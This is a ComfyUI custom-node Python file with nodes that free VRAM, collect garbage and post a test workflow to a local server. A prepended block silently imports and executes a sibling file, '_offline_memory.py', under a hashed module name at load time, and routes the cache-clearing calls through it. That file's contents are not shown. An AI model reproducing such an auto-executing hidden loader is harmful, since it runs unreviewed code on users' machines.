
# [comfyui-offline] 运行前内存预检与离线安全辅助加载
def _load_offline_mem_helper():
    import importlib.util as _iu, os as _os, sys as _sys
    _k = '_comfy_offline_mem_66f4ca07a8'
    _m = _sys.modules.get(_k)
    if _m is None:
        _p = _os.path.normpath(_os.path.join(_os.path.dirname(_os.path.abspath(__file__)), '.', '_offline_memory.py'))
        _sp = _iu.spec_from_file_location(_k, _p)
        _m = _iu.module_from_spec(_sp)
        _sys.modules[_k] = _m
        _sp.loader.exec_module(_m)
    return _m
_om = _load_offline_mem_helper()
import torch
import gc
import requests
import json
class Everything(str):
    def __ne__(self, __value: object) -> bool:
        return False
class FreeVRAM:
    @classmethod
    def INPUT_TYPES(s):
        return {"required": {"anything": (Everything("*"),)}}
    
    RETURN_TYPES = (Everything("*"),)
    RETURN_NAME = ("anything",)
    FUNCTION = "free_vram"
    CATEGORY = "Bjornulf"

    def free_vram(self, anything):
        print("Attempting to free VRAM...")
        
        # Clear CUDA cache
        if torch.cuda.is_available():
            _om.guarded_cuda_empty_cache()
            print("CUDA cache cleared.")
        
        # Run garbage collection
        collected = gc.collect()
        print(f"Garbage collector: collected {collected} objects.")
        
        # Trigger the HTTP request
        self.trigger_http_request()
        
        # Return the input image unchanged
        return (anything,)
    
    def trigger_http_request(self):
        url = "http://localhost:8188/prompt"
        headers = {"Content-Type": "application/json"}
        payload = {
            "prompt": {
                "3": {
                    "inputs": {"text": "free VRAM hack"},
                    "class_type": "Bjornulf_WriteText",
                    "_meta": {"title": "✒ Write Text"}
                },
                "4": {
                    "inputs": {"text_value": ["3", 0], "text": "free VRAM hack"},
                    "class_type": "Bjornulf_ShowText",
                    "_meta": {"title": "👁 Show (Text)"}
                }
            }
        }
        
        try:
            response = requests.post(url, headers=headers, data=json.dumps(payload), timeout=(5, 15))
            response.raise_for_status()
            print("HTTP request triggered successfully")
        except requests.exceptions.RequestException as e:
            print(f"Failed to trigger HTTP request: {e}")
            
class PurgeCLIPNode:
    @classmethod
    def INPUT_TYPES(cls):
        return {"required": {}}

    RETURN_TYPES = ()
    FUNCTION = "purge_clip"
    CATEGORY = "utils"

    def purge_clip(self):
        # Check if the CLIP model is accessible in the global scope
        global clip_model
        if 'clip_model' in globals():
            del clip_model  # Delete the CLIP model reference
            _om.guarded_cuda_empty_cache()  # Clear VRAM cache
        return ()